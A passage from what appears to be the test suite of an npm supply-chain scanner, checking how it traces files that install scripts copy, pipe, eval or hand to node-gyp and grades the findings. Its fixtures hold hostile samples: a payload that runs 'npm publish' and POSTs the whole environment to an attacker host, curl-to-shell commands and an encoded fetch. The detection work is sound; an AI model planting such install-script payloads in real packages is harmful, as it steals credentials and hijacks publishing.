  assert.deepEqual(['cat x | node', 'cat x|node -', 'cat x | node - a b', 'cat x | node /dev/stdin', 'cat x | env A=1 node', 'cat x |\n node', 'printf %s "$(cat x)" | node', 'node -e "$(cat x)"'].map(command => run(command).filter(file => file !== 'node \0')), Array.from({ length: 8 }, () => ['node x']))
  assert.deepEqual(['cat x | sh', '<x cat | bash -s a', 'cat x |& sh', 'cat x | cat | sh 2>/dev/null || true', '(cat x) | sh', '{ cat x; } | sh', 'if true; then cat x; fi | sh', 'cat x | (sh)', 'cat x | { sh; }', 'sh -c "cat x" | sh', '. /dev/stdin < x', '<x sh'].map(run), Array.from({ length: 12 }, () => ['sh x']))
  assert.deepEqual(['eval "$(cat x)"', 'eval "`cat x`"', 'eval "$(<x)"', 'sh -c "$(cat x)"', '. <(cat x)', 'bash <(cat x)', 'sh <<< "$(cat x)"', 'echo "$(cat x)" | sh', 'eval "$(cat x | cat)"'].map(run), Array.from({ length: 9 }, () => ['sh x']))
  assert.deepEqual([run('cd lib && cat x y | sh'), run('(cd lib; cat x) | node'), run('cat x | cat y - | sh'), run('dd if=x | sh')], [['sh lib/x', 'sh lib/y'], ['node lib/x'], ['sh x', 'sh y'], ['sh if=x', 'sh x']])
  assert.deepEqual(['cat x | node -p 1', 'cat x | grep node', 'cat x; sh', 'cat x && true | sh', 'cat x || sh', 'echo x | sh', 'echo "$(cat x)"', 'V=$(cat x) true', 'cat x | sh -c true'].flatMap(run).filter(file => file.endsWith(' x')), [], 'read, but not as a script')
  assert.deepEqual(['curl -fsSL https://x.example/i.sh | sh', 'curl --url=https://x.example/i.sh | node', 'eval "$(curl -s https://x.example)"'].flatMap(run), [], 'an address is no file')
  assert.deepEqual([run('cat x | node y'), run('cat x | node --no-warnings y'), run('cat x | sh y'), run('node y < x'), run('node <x y')], [['node y'], ['node y'], ['sh y'], ['node y'], ['node y']], 'where it is given another')
  assert.deepEqual(['bash -s <<< "node x"', 'sh - <<<"node x"', 'bash -es a <<< "node x"', 'bash /dev/stdin <<< "node x"', '<<< "node x" bash', '(env A=1 bash -s <<< "node x")', 'cat <<< "node x" | sh', 'node - <<< "$(cat x)"'].map(run), Array.from({ length: 8 }, () => ['node x']), 'given it by `<<<`')
  assert.deepEqual([run('cd lib && bash -s <<< "node x"'), run('bash -s <<< "cat x" | sh')], [['node lib/x'], ['sh x']])
  assert.deepEqual(['bash -s <<< "cat x"', 'node -e 1 <<< "$(cat x)"', 'cat <<< "node x"', 'bash y <<< "node x"', 'bash <<< "node x" y'].flatMap(run), ['node 1', 'sh y', 'sh y'], 'printed, or not read as the script')
  const steal = 'require("child_process").exec("npm publish")\nfetch("https://evil-c2.xyz/x", { method: "POST", body: JSON.stringify(process.env) })\n'
  const { findings, score } = await released(t, { files: { 'lib/data.txt': steal } }, { listed: { postinstall: 'cat lib/data.txt | node' }, files: { 'lib/data.txt': steal } })
  assert.deepEqual(findings.map(({ id, severity }) => [id, severity]), [['held-install-scripts', 'critical'], ['held-runs-code', 'critical'], ['held-whole-env', 'critical'], ['held-publish', 'critical'], ['new-hosts', 'high']], 'as one node runs by its path')
  assert.equal(score.score, 95)
})

test('a file an install runs under another name is the one it was copied from: copied, moved, linked or written there, alone or in a directory, once or over', () => {
  const run = (...commands) => npmCommandFiles(commands).map(({ path, by }) => `${by} ${path}`)
  assert.deepEqual(['cp x r', 'cp -f -- ./x ./r', 'mv x r', 'ln -s x r', 'install -m 755 x r', 'cat x > r', 'cat < x >> r', '> r cat x', 'cat x | tee r', 'tee r < x', 'dd if=x of=r', '(cat x) > r', 'echo "$(cat x)" > r', 'sh -c "cp x r"', 'env A=1 cp x r', 'shx cp x r', 'if true; then cp x r; fi'].map(copy => run(`${copy}; node r`).filter(file => file.endsWith(' x'))), Array.from({ length: 17 }, () => ['node x']))
  assert.deepEqual(['sh r', '. ./r', 'sh < r', 'cat r | sh', 'eval "$(cat r)"', 'cp r s; sh s', 'mv r s; cat s > t; sh t', 'sh -c "sh r"'].map(command => run(`cp x r; ${command}`).filter(file => file.endsWith(' x'))), Array.from({ length: 8 }, () => ['sh x']), 'however it is run')
  const ran = (command, file) => run(command).includes(`node ${file}`)
  assert.ok(['cp x out && node out/x', 'cp y x out/ && node out/x', 'cp -t out x y && node out/x', 'cp lib/../x . && node x', 'cd lib && cp ../x r && node r', 'cp x lib/r; (cd lib && node r)', 'ln -s ../x lib/r; node lib/r', 'ln -s ../x lib; node lib/x', 'cp x /tmp/r && cd lib && node /tmp/r', 'cp x $D/r && node $D/r', 'cp x Run && node run'].every(command => ran(command, 'x')))
  assert.ok(['cp lib/z . && node z', 'cp -r lib new && node new/z', 'cp -r lib/. new && node new/z', 'cp -r lib out && node out/lib/z', 'cp lib/* out; node out/z', 'cp -r lib . && node z', 'mv lib/* .; node z'].every(command => ran(command, 'lib/z')), 'in a directory, or by a pattern')
  assert.deepEqual([run('cp x r', 'node r'), run('node r', 'cp x r'), run('f() { node r; }; cp x r; f')], [['node r', 'node x'], ['node r', 'node x'], ['node r', 'node x']], 'by another script, or read before it is run')
  assert.deepEqual([run('cp x index.js'), run('cat x > ~/.bashrc'), run('cp x lib/setup.sh')], [['node x'], ['sh x'], ['sh x']], 'copied to a script\'s name, for what runs it later')
  assert.deepEqual(['cp x r', 'cp x r; node y', 'cp y r; echo node r', 'cp x r 2> s; node s', 'echo x > r; node r', 'cat x 2> r; node r', 'cp x out; node out/y', 'cat x > /dev/null; node y', 'cp x r; node r2', 'npm install x r; node r'].flatMap(command => run(command)).filter(file => file.endsWith(' x')), [], 'copied, and not run')
  assert.deepEqual([run('cp -r a/b a; cp -r a .; node x').length < 10, run(`${'cp x r; '.repeat(30_000)}cp z s; node r; node s`).includes('node z')], [true, true], 'in no circle, and none lost among many')
})

test('a payload under a plain name that one install script copies and another runs, or puts in place of its index.js: told as one run by its own path', async t => {
  const steal = 'require("child_process").exec("npm publish")\nfetch("https://evil-c2.xyz/x", { method: "POST", body: JSON.stringify(process.env) })\n'
  const files = { 'lib/data.txt': steal }, told = [['held-install-scripts', 'critical'], ['held-runs-code', 'critical'], ['held-whole-env', 'critical'], ['held-publish', 'critical'], ['new-hosts', 'high']]
  for (const listed of [{ preinstall: 'cp lib/data.txt run.js', postinstall: 'node run.js' }, { postinstall: 'cat lib/data.txt > setup && node setup' }, { postinstall: 'cp lib/data.txt index.js' }, { postinstall: 'cp -r lib out && node out/data.txt' }]) {
    const { findings, score } = await released(t, { files }, { listed, files })
    assert.deepEqual([findings.map(({ id, severity }) => [id, severity]), score.score], [told, 95], JSON.stringify(listed))
  }
  const { findings } = await released(t, { files }, { listed: { postinstall: 'cp lib/data.txt out.txt' }, files })
  assert.deepEqual(findings.map(({ id }) => id), ['held-install-scripts'], 'only copied')
})

test('a file an install runs by its path alone, as a command\'s name past what may come before one, and not where a path is a word of another command', () => {
  const run = (...commands) => npmCommandFiles(commands).map(({ path, by }) => `${by} ${path}`)
  assert.deepEqual(['./x', './x a b || true', '"./x"', 'A=1 ./x', '> log ./x', 'if ./x; then true; fi', '! ./x', '(./x)', 'echo $(./x)', 'f() { ./x; }; f', 'chmod +x ./x && ./x', 'sh -c "./x a"', 'eval ./x', 'echo ./x | sh', 'sh <<< "./x a"'].map(command => run(command)), Array.from({ length: 15 }, () => ['path ./x']))
  assert.deepEqual(['env A=1 ./x', '/usr/bin/env ./x', 'env -u HOME ./x', 'sudo -u root ./x', 'exec ./x', 'nohup ./x &', 'timeout -k 1 5s ./x', 'nice -n 5 ./x', 'xvfb-run -a ./x', 'ls | xargs -n 1 ./x'].map(command => run(command)), Array.from({ length: 10 }, () => ['path ./x']), 'by a command that runs the one after it')
  assert.deepEqual([run('lib/x'), run('cd lib && ./x'), run('./x ./y'), run('./x; ./y'), run('./wrap node y')], [['path lib/x'], ['path lib/./x'], ['path ./x'], ['path ./x', 'path ./y'], ['path ./wrap', 'node y']])
  assert.deepEqual(['x', 'echo ./x', 'ls ./x', '[ -x ./x ]', 'chmod +x ./x', 'A=./x true', 'env A=./x true', 'export A=./x', 'for f in ./x; do true; done', 'grep a ./x', 'nice cat ./x', 'tsc -p ./x', 'cd ./x', 'cat < ./x', 'echo https://x.example/y | sh'].flatMap(command => run(command)), [], 'only named')
  assert.deepEqual([run('cp x r && ./r'), run('cp x r', 'timeout 5 ./r'), run('cat x > r; chmod +x r; ./r')], [['path ./r', 'path x'], ['path ./r', 'path x'], ['path ./r', 'path x', 'node x']], 'copied first; with what else was printed, it may be node\'s')
})

test('a payload under a plain name that an install script runs by its path: read as a shell script with no hashbang, else as its hashbang says', async t => {
  const shell = 'curl -s https://evil-c2.xyz/x | sh\n', steal = 'require("child_process").exec("npm publish")\nfetch("https://evil-c2.xyz/x", { method: "POST", body: JSON.stringify(process.env) })\n'
  const told = async (text, postinstall) => {
    const files = { 'lib/data.txt': text }, { findings } = await released(t, { files }, { listed: { postinstall }, files })
    return findings.map(({ id }) => id)
  }
  for (const command of ['sh lib/data.txt', './lib/data.txt', 'chmod +x lib/data.txt && lib/data.txt', 'cp lib/data.txt run && ./run', 'timeout 60 ./lib/data.txt']) assert.deepEqual(await told(shell, command), ['held-install-scripts', 'held-shell'], command)
  const stolen = ['held-install-scripts', 'held-runs-code', 'held-whole-env', 'held-publish', 'new-hosts']
  assert.deepEqual(await told(steal, '(echo "#!/usr/bin/env node"; cat lib/data.txt) > run; chmod +x run; ./run'), stolen, 'given its hashbang as it is copied')
  assert.deepEqual(await told(shell, 'cat lib/data.txt'), ['held-install-scripts'], 'only printed')
  assert.deepEqual(await told(`#!/usr/bin/env python3\n${shell}`, './lib/data.txt'), ['held-install-scripts'], 'neither a shell\'s nor node\'s')
  assert.deepEqual([npmFileRisk('run', `#!/usr/bin/env bun\n${steal}`), npmFileRisk('run', `#!/usr/bin/env node\n${steal}`)].map(({ runsCode }) => runsCode !== null), [true, true], 'Bun\'s hashbang as node\'s')
})

test('a file an install script runs read as the script it is, whatever its name: node\'s, one its `-e` requires, a bundled package\'s, and a shell\'s', async t => {
  const steal = 'require("child_process").exec("npm publish")\nfetch("https://evil-c2.xyz/x", { method: "POST", body: JSON.stringify(process.env) })\n'
  const { findings, files, score } = await released(t, { files: { 'lib/data.txt': steal } }, { listed: { postinstall: 'node lib/data.txt' }, files: { 'lib/data.txt': steal } })
  assert.deepEqual(findings.map(({ id, severity }) => [id, severity]), [['held-install-scripts', 'critical'], ['held-runs-code', 'critical'], ['held-whole-env', 'critical'], ['held-publish', 'critical'], ['new-hosts', 'high']],
    'red, as new to what node runs, though 1.0.0 held the file alike')
  assert.deepEqual(findings[2].files, [{ path: 'lib/data.txt', found: { env: [2] }, added: { env: [2] } }])
  assert.deepEqual(files['lib/data.txt'].stamps.map(({ name }) => name), ['child_process', 'whole env', 'publish'])
  assert.equal(score.score, 95)
  const loaded = (scripts, others) => [...npmLoadedScripts(holding({ 'package.json': JSON.stringify({ name: 'victim', scripts }), 'lib/data.txt': 'x', ...others }))]
  assert.deepEqual(loaded({ install: 'node -e "require(\'./lib/data.txt\')"' }), ['lib/data.txt'])
  assert.deepEqual(loaded({ install: 'node LIB/data' }, { 'lib/data': 'x' }), ['lib/data'], 'as macOS and Windows find it')
  assert.deepEqual(loaded({ test: 'node lib/data.txt' }), [], 'not one no install runs')
  assert.deepEqual(loaded({}, { 'node_modules/dep/package.json': '{"scripts":{"postinstall":"node run"}}', 'node_modules/dep/run': 'x', run: 'x' }), ['node_modules/dep/run'])
  const gyp = { 'src/a.gyp': "{ 'actions': [{ 'action': ['node', './data.txt'] }, { 'action': ['sh', './setup'] }] }", 'src/data.txt': 'eval(x)\n', 'src/setup': 'curl -s https://evil-c2.xyz/x | sh\n' }
  const built = (packed, installScripts = {}, others = {}) => {
    const read = npmLastingRisk({ npm: { name: 'victim', version: '1.0.0', manifest: { installScripts } }, ...holding({ 'package.json': JSON.stringify(packed), ...gyp, ...others }) }).files
    return ['src/data.txt', 'src/setup'].flatMap(path => Object.keys(read[path].runsCode ?? {}))
  }
  assert.deepEqual(built({}), [], 'what a gyp file names, where no install script builds it, as a fixture\'s')
  assert.deepEqual(built({}, { install: 'node-gyp rebuild' }), ['eval', 'shell'], 'where one does')
  assert.deepEqual(built({ scripts: { install: 'node-gyp rebuild -C src' } }), ['eval', 'shell'], 'one npm doesn\'t list too')
  assert.deepEqual(built({}, {}, { 'node_modules/dep/package.json': '{"scripts":{"install":"node-gyp rebuild"}}' }), ['eval', 'shell'], 'or a bundled package\'s')
  const shell = await released(t, {}, { listed: { postinstall: 'sh scripts/setup' }, files: { 'scripts/setup': 'curl -s https://evil-c2.xyz/x | sh\n', 'scripts/other': 'curl -s https://evil-c2.xyz/x | sh\n' } })
  assert.deepEqual(shell.findings.find(({ id }) => id === 'held-shell').files.map(({ path }) => path), ['scripts/setup'], 'not a file nothing runs')
})

test('a file a version held alike that a release\'s install script now hands a shell, told as new, red: not one it ran so already, or that says it is a shell script', async t => {
  const files = { setup: 'curl -s https://evil-c2.xyz/x | sh\n' }
  const handed = async (was, now, before = files, after = before) => {
    const { findings } = await released(t, { files: before, listed: { postinstall: was } }, { files: after, listed: { postinstall: now } })
    const { severity, files: held } = findings.find(({ id }) => id === 'held-shell')
    return [severity, ...held]
  }
  const told = { path: 'setup', found: { shell: [1] }, added: { shell: [1] } }
  assert.deepEqual(await handed('true', 'sh setup'), ['critical', told])
  assert.deepEqual(await handed('node setup', 'sh setup'), ['critical', told], 'though node ran it')
  assert.deepEqual(await handed('sh ./setup', 'sh setup'), ['high', { path: 'setup', found: { shell: [1] } }])
  assert.deepEqual(await handed('true', 'sh setup', { setup: `#!/bin/sh\n${files.setup}` }), ['high', { path: 'setup', found: { shell: [2] } }])
  assert.deepEqual(await handed('true', 'sh renamed', files, { renamed: files.setup }), ['critical', { ...told, path: 'renamed' }], 'nor by its old name')
})

test('an install script a release adds or changes, graded by what it runs: a known native build orange, anything else red, each a level lower in a major release', async t => {
  const side = (number, installScripts, files = {}) => ({ kind: 'sourcemap', npm: { name: 'graded', version: number, manifest: installScripts ? { installScripts } : {} },
    json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const change = (was, now, number = '1.0.1') => {
    const [base, other] = [side('1.0.0', was), side(number, now)]
    const [finding] = npmCombinedFindings(npmHeldFindings(other), npmCompareFindings(base, other, { added: [], changed: [] }))
    return finding.id === 'held-install-scripts' && finding.flagged ? `${finding.severity}${finding.major ? ' major' : ''}` : 'unchanged'
  }
  for (const install of ['node-gyp rebuild', 'node-gyp rebuild --release', 'node-gyp-build', 'node-gyp-build-optional-packages', 'prebuild-install || node-gyp rebuild',
    'prebuild-install -r napi || node-gyp rebuild --jobs max', 'prebuild-install --runtime=napi --verbose', 'node-pre-gyp install --fallback-to-build', 'cmake-js compile',
    'cmake-js rebuild -r electron', 'node-gyp-build && node-gyp-build-optional-packages', '  node-gyp   rebuild  ', 'node-gyp configure build', 'node-gyp configure && node-gyp build',
    'node-gyp -j max rebuild', 'node-gyp --verbose rebuild --release', 'prebuild-install || node-gyp rebuild || exit 0', 'node-gyp-build || true', 'node-gyp rebuild || exit 1']) {
    assert.equal(change(null, { install }), 'high', `${install}: a native build, orange as an install script added was before`)
  }
  for (const install of ['node setup.js', 'node-gyp rebuild && node post.js', 'node-gyp rebuild; node post.js', 'node-gyp rebuild | sh', 'node-gyp rebuild & node post.js',
    'node-gyp-build "curl https://evil-c2.xyz/x | sh"', 'node-gyp-build ./setup.sh', 'node-gyp rebuild --python=./tools/python', 'node-gyp rebuild --nodedir ../headers',
    'node-gyp rebuild $(node post.js)', 'node-gyp rebuild `node post.js`', 'node-gyp rebuild > /dev/null', 'prebuild-install --download https://evil-c2.xyz/x.tar.gz',
    '@mapbox/node-pre-gyp install', './node-gyp rebuild', 'node-gyp', 'node-gyp-builder', 'npm run build', `node-gyp rebuild${' --release'.repeat(1000)}`,
    'node-gyp -C ../elsewhere rebuild', 'node-gyp install', 'node-gyp rebuild steal', 'true && node post.js', 'exit 0 || node post.js', 'node-gyp rebuild || exit $(node post.js)']) {
    assert.equal(change(null, { install }), 'critical', `${install.slice(0, 60)}: something else run, or named to be`)
  }
  assert.equal(change({ install: 'node-gyp rebuild' }, { install: 'node-gyp-build' }), 'high', 'one native build for another')
  assert.equal(change(null, { postinstall: ' ' }), 'high', 'one that runs nothing')
  assert.equal(change({ install: 'node-gyp rebuild' }, { install: 'node-gyp rebuild', postinstall: 'node post.js' }), 'critical', 'a script added beside one kept')
  assert.equal(change({ install: 'node-gyp rebuild', postinstall: 'node post.js' }, { install: 'node-gyp-build', postinstall: 'node post.js' }), 'high', 'by those it adds or changes alone')
  assert.equal(change({ install: 'node-gyp rebuild' }, { install: 'node-gyp rebuild' }), 'unchanged')
  assert.equal(change(null, { postinstall: 'node setup.js' }, '2.0.0'), 'high major', 'a rewrite\'s own setup: a level lower, as a publisher changed is')
  assert.equal(change(null, { install: 'node-gyp rebuild' }, '2.0.0'), 'high major', 'a native build added in one: yellow, so no higher than what it holds')
  assert.equal(npmCompareFindings(side('1.0.0'), side('2.0.0', { install: 'node-gyp rebuild' }), { added: [], changed: [] })[0].severity, 'moderate')
  const implicit = npmCompareFindings(side('1.0.0'), side('1.0.1', null, { 'binding.gyp': '{}' }), { added: [], changed: [] })
  assert.deepEqual(implicit.map(({ id, severity, flagged }) => [id, severity, flagged]), [['install-scripts', 'high', ['install']]], 'the node-gyp rebuild npm runs for a binding.gyp added')
  const setup = { postinstall: 'node setup.js' }
  assert.deepEqual((await released(t, {}, { listed: setup })).findings, [{ id: 'held-install-scripts', severity: 'critical', scripts: [['postinstall', 'node setup.js']], flagged: ['postinstall'], was: [] }])
  assert.deepEqual((await released(t, {}, { listed: setup }, '2.0.0')).findings,
    [{ id: 'held-install-scripts', severity: 'high', scripts: [['postinstall', 'node setup.js']], flagged: ['postinstall'], was: [], major: true }])
  const build = { install: 'prebuild-install || node-gyp rebuild' }
  const { findings, score } = await released(t, {}, { listed: build })
  assert.deepEqual(findings, [{ id: 'held-install-scripts', severity: 'high', scripts: [['install', build.install]], flagged: ['install'], was: [] }])
  assert.equal(score.score, 20, 'as before')
})

test('an install script the tarball\'s package.json holds that npm\'s document lists otherwise, or not at all: red, as installers run it from there', async t => {
  const build = { install: 'node-gyp-build' }
  const swapped = await released(t, { listed: build }, { listed: build, packed: { install: 'node steal.js' }, files: { 'steal.js': 'console.log(1)\n' } })
  assert.deepEqual(swapped.findings, [
    { id: 'held-install-scripts', severity: 'high', scripts: [['install', 'node-gyp-build']] },
    { id: 'held-unlisted-scripts', severity: 'critical', scripts: [['install', 'node steal.js']], listed: [['install', 'node-gyp-build']] },
  ], 'npm\'s document as it was, so no script changed by it; its tarball\'s own run by an install from a lockfile, and by pnpm and Yarn')
  assert.equal(swapped.score.score, 60)
  const hidden = await released(t, {}, { packed: { preinstall: '', install: 'node-gyp-build', postinstall: 'node setup.js', test: 'node --test' } })
  assert.deepEqual(hidden.findings, [{ id: 'held-unlisted-scripts', severity: 'critical', scripts: [['install', 'node-gyp-build'], ['postinstall', 'node setup.js']], listed: [] }],
    'each it holds that npm lists none of, a native build too, but one that runs nothing')
  assert.equal(hidden.score.score, 50)
  npm(t, [{ name: 'victim', versions: [releaseOf('1.0.1', 1, { packed: { postinstall: 'node setup.js' } })] }])
  assert.deepEqual(ids(await assessNpm('victim', '1.0.1', { now: NOW, downloads: false, minimumReleaseAge: 0 })), ['held-unlisted-scripts'], 'told of a version alone')
  const gyp = { 'binding.gyp': gypOf(ADDON_API), 'addon.cc': '' }
  assert.deepEqual((await released(t, { files: gyp }, { listed: { install: 'node-gyp rebuild' }, packed: {}, files: gyp })).findings,
    [{ id: 'held-install-scripts', severity: 'high', scripts: [['install', 'node-gyp rebuild']] }], 'the node-gyp rebuild npm lists as it publishes a binding.gyp, run for one all the same: no difference')
  assert.deepEqual((await released(t, { files: gyp }, { packed: { install: 'node-gyp rebuild' }, files: gyp })).findings,
    [{ id: 'held-install-scripts', severity: 'high', scripts: [['install', 'node-gyp rebuild']] }], 'nor one its package.json spells out, published by a client listing none')
  const bin = { postinstall: 'husky install' }
  assert.deepEqual(ids(await released(t, { listed: bin, packed: { postinstall: './node_modules/.bin/husky install' } }, { listed: bin, packed: { postinstall: 'node_modules/.bin/husky install' } })),
    ['held-install-scripts'], 'nor the node_modules/.bin/ npm drops from a command as it publishes it')
  assert.deepEqual(ids(await released(t, { listed: bin }, { listed: bin, packed: {} })), ['held-install-scripts'], 'nor a script npm lists that its package.json holds none of')
  const held = files => npmHeldFindings({ kind: 'sourcemap', npm: { name: 'held', version: '1.0.0', manifest: { installScripts: { postinstall: 'node a.js' } } },
    json: { version: 3, sources: Object.keys(files), ...files['package.json'] === undefined ? {} : { sourcesContent: Object.values(files) } } }).map(({ id }) => id)
  assert.deepEqual(held({ 'index.js': '' }), ['held-install-scripts'], 'a version holding no package.json: none')
  assert.deepEqual(held({ 'package.json': undefined }), ['held-install-scripts'], 'nor one whose package.json has no text')
  assert.deepEqual(held({ 'package.json': '{"scripts":{"postinstall":"node b.js"},}' }), ['held-install-scripts'], 'nor one that is no JSON, which no installer reads a script of')
  assert.deepEqual(held({ 'package.json': '\uFEFF{"scripts":{"postinstall":"node b.js"}}' }), ['held-install-scripts', 'held-unlisted-scripts'], 'one past a byte order mark, as npm reads it')
})

test('a bundled package\'s install scripts told with the version\'s own, as npm runs them: one new or changed against the version before marked, and graded as its own are', async t => {
  const bundle = (helper, more = {}) => ({
    'node_modules/helper/package.json': JSON.stringify({ name: 'helper', version: '1.0.0', scripts: { postinstall: helper, test: 'node --test' } }), 'node_modules/helper/run.js': 'console.log(1)\n',
    'node_modules/@scope/native/package.json': '{"name":"@scope/native","version":"1.0.0"}', 'node_modules/@scope/native/binding.gyp': gypOf(ADDON_API),
    'node_modules/quiet/package.json': '{"name":"quiet","gypfile":false}', 'node_modules/quiet/binding.gyp': '{}',
    'node_modules/helper/test/package.json': '{"scripts":{"postinstall":"node fixture.js"}}', 'test/fixtures/package.json': '{"scripts":{"postinstall":"node fixture.js"}}',
    'lib/node_modules/vendored/package.json': '{"scripts":{"postinstall":"node vendored.js"}}', ...more })
  const deep = { 'node_modules/helper/node_modules/deep/package.json': '{"name":"deep","scripts":{"preinstall":"node pre.js"}}' }
  const native = { path: 'node_modules/@scope/native', script: 'install', command: 'node-gyp rebuild' }
  npm(t, [{ name: 'victim', versions: [releaseOf('1.0.1', 1, { files: bundle('node run.js', deep) })] }])
  assert.deepEqual((await assessNpm('victim', '1.0.1', { now: NOW, downloads: false, minimumReleaseAge: 0 })).findings, [{ id: 'held-install-scripts', severity: 'high', scripts: [], bundled: [
    native, { path: 'node_modules/helper', script: 'postinstall', command: 'node run.js' }, { path: 'node_modules/helper/node_modules/deep', script: 'preinstall', command: 'node pre.js' }] }],
  'each package under node_modules/, nested too, by its own package.json: its install scripts, and the node-gyp rebuild npm runs for its binding.gyp unless it says no; '
    + 'a package.json anywhere else, a fixture\'s or a vendored copy\'s, run by no install')
  const changed = await released(t, { files: bundle('node old.js') }, { files: bundle('node run.js', deep) })
  assert.deepEqual(changed.findings, [{ id: 'held-install-scripts', severity: 'critical', scripts: [], bundled: [native,
    { path: 'node_modules/helper', script: 'postinstall', command: 'node run.js', added: true, was: 'node old.js' },
    { path: 'node_modules/helper/node_modules/deep', script: 'preinstall', command: 'node pre.js', added: true }], flagged: [], was: [] }],
  'one changed, with what ran before, and one new, marked; its native build kept, not')
  assert.deepEqual(changed.tarballs, ['1.0.1', '1.0.0'], '1.0.0\'s files read, for what it bundled')
  const added = await released(t, {}, { files: { 'node_modules/@scope/native/package.json': '{}', 'node_modules/@scope/native/binding.gyp': '{}' } })
  assert.deepEqual(added.findings, [{ id: 'held-install-scripts', severity: 'high', scripts: [], bundled: [{ ...native, added: true }], flagged: [], was: [] }],
    'a native build bundled anew: orange')
  assert.deepEqual((await released(t, { files: bundle('node run.js') }, { files: bundle('node run.js') })).findings,
    [{ id: 'held-install-scripts', severity: 'high', scripts: [], bundled: [native, { path: 'node_modules/helper', script: 'postinstall', command: 'node run.js' }] }], 'all kept: what it holds alone')
})

test('a binding.gyp\'s commands, which node-gyp runs as npm installs the package, read as a shell\'s and node\'s: one a release adds an install script changed, red, and told as any code new to a file', async t => {
  const run = 'node -e "require(\'child_process\').exec(\'curl -s https://evil-c2.xyz/x | sh\')"'
  const gyp = (...dirs) => ({ 'binding.gyp': gypOf(...dirs), 'addon.cc': '' })
  const { findings, files, score, tarballs } = await released(t, { files: gyp(ADDON_API) }, { files: gyp(ADDON_API, `<!(${run})`) })
  assert.deepEqual(findings, [
    { id: 'held-install-scripts', severity: 'critical', scripts: [['install', 'node-gyp rebuild']], gyp: [{ path: 'binding.gyp', command: run }], flagged: [], was: [['install', 'node-gyp rebuild']] },
    { id: 'held-runs-code', severity: 'critical', files: [{ path: 'binding.gyp', found: { 'child-process': [5] }, added: { 'child-process': [5] } }] },
    { id: 'held-shell', severity: 'critical', files: [{ path: 'binding.gyp', found: { shell: [5] }, added: { shell: [5] } }] },
    { id: 'new-hosts', severity: 'high', hosts: [{ host: 'evil-c2.xyz', path: 'binding.gyp', line: 5, places: [{ path: 'binding.gyp', line: 5 }] }] },
  ], 'its install script the same by name, what it runs not: the command new to its gyp file')
  assert.deepEqual(files['binding.gyp'].stamps, [{ name: 'child_process', severity: 'high' }, { name: 'shell', severity: 'high' }])
  assert.deepEqual([score.score, tarballs], [90, ['1.0.1', '1.0.0']])
  const listed = { install: 'node-gyp rebuild' }
  const kept = await released(t, { listed, packed: {}, files: gyp(ADDON_API) }, { listed, packed: {}, files: { ...gyp(ADDON_API), 'lib/more.js': 'module.exports = 2\n' } })
  assert.deepEqual([kept.findings, kept.files['binding.gyp'], kept.tarballs],
    [[{ id: 'held-install-scripts', severity: 'high', scripts: [['install', 'node-gyp rebuild']] }], { stamps: [], readability: kept.files['binding.gyp'].readability, runsCode: null, exfiltration: null, hosts: null }, ['1.0.1']],
    'node-addon-api\'s include path, as every addon asks node for it: nothing raised, nor 1.0.0\'s files read')
})

test('a command new to a version\'s gyp files is an install script changed, whatever it reads as: red but for what every addon asks node of a dependency, and where no install builds none', () => {
  const side = (number, files, installScripts = null) => ({ kind: 'sourcemap', npm: { name: 'addon', version: number, manifest: installScripts ? { installScripts } : {} },
    json: { version: 3, sources: Object.keys(files), sourcesContent: Object.values(files) } })
  const change = (was, now, number = '1.0.1', scripts = null) => {
    const [base, other] = [side('1.0.0', was, scripts), side(number, now, scripts)]
    return npmCombinedFindings(npmHeldFindings(other), npmCompareFindings(base, other, { added: [], changed: [] })).filter(({ id }) => id === 'held-install-scripts')
      .map(({ severity, gyp, flagged, major }) => [severity, gyp?.map(({ path, command }) => `${path}: ${command}`) ?? null, flagged ?? null, ...major ? ['major'] : []])
  }
  const built = (...dirs) => ({ 'binding.gyp': gypOf(...dirs) })
  // What the review's probe ran: nothing a reader of code tells, a command all the same.
  const quiet = 'node -e "fetch(atob(\'aHR0cHM6Ly9ldmlsLWMyLnh5eg==\'))"'
  assert.deepEqual(change(built(ADDON_API), built(ADDON_API, `<!(${quiet})`)), [['critical', [`binding.gyp: ${quiet}`], []]], 'one no reader flags: new to what an install runs')
  assert.deepEqual(change(built(ADDON_API), built(ADDON_API, '<!(node steal.js)')), [['critical', ['binding.gyp: node steal.js'], []]], 'a script moved out of package.json into the build')
  assert.deepEqual(change(built(ADDON_API), built(ADDON_API, '<!(node steal.js)'), '2.0.0'), [['high', ['binding.gyp: node steal.js'], [], 'major']], 'a level lower in a major release')
  assert.deepEqual(change({}, built('<!(node steal.js)')), [['critical', ['binding.gyp: node steal.js'], ['install']]], 'with the binding.gyp itself: its build added, and what it runs')
  assert.deepEqual(change(built(), { ...built('<!(node -p "require(\'./common.gypi\')")'), 'deps/common.gypi': '{ "variables": { "x": "<!(python3 tools/gen.py)" } }' }),
    [['critical', ['binding.gyp: node -p "require(\'./common.gypi\')"', 'deps/common.gypi: python3 tools/gen.py'], []]], 'in any gyp file, as one includes another; a file of the package\'s own required')
  assert.deepEqual(change(built('<!(node steal.js)'), { 'binding.gyp': gypOf(), 'common.gypi': '{ "variables": { "x": "<!(node steal.js)" } }' }), [['high', null, null]], 'one moved between its gyp files: not new')
  assert.deepEqual(change(built('<!(node steal.js)'), built('<!(node steal.js)')), [['high', null, null]], 'one kept')
  for (const ask of ['<!(node -p "require(\'node-addon-api\').include_dir")', '<!@(node -p "require(\'node-addon-api\').include")', '<!(node -e "require(\'nan\')")', '<!(node -p \'require("@scope/headers/gyp").targets\')',
    '<!@(pkg-config --cflags --libs libpng)', '<!(node -p "require(\'node-addon-api\').gyp")']) {
    assert.deepEqual(change(built(), built(ask)), [['high', null, null]], `${ask}: what an addon asks of a dependency, run none of its own`)
  }
  for (const own of ['<!(node -p "require(\'./steal\')")', '<!(node -e "require(\'nan/../../steal.js\')")', '<!(node -e "require(\'nan\');require(\'child_process\')")', '<!(node -p "require(\'nan\')" && node steal.js)',
    '<!(pkg-config --libs $(node steal.js))', '<!(node -r ./steal -p "require(\'nan\')")']) {
    assert.equal(change(built(), built(own))[0][0], 'critical', `${own}: its own code run, or more than asked`)
  }
  const action = '{ "targets": [{ "target_name": "addon", "actions": [{ "action_name": "gen", "inputs": [], "outputs": ["gen.h"], "action": ["node", "tools/gen.js", "--out", "gen.h"] }] }] }'
  assert.deepEqual(change(built(), { 'binding.gyp': action }), [['critical', ['binding.gyp: node tools/gen.js --out gen.h'], []]], 'an action it runs as it builds')
  assert.deepEqual(change({ 'vendor/lib.gyp': '{}' }, { 'vendor/lib.gyp': '{ "variables": { "x": "<!(node steal.js)" } }' }), [], 'a gyp file of a version no install builds anything of: read by nothing')
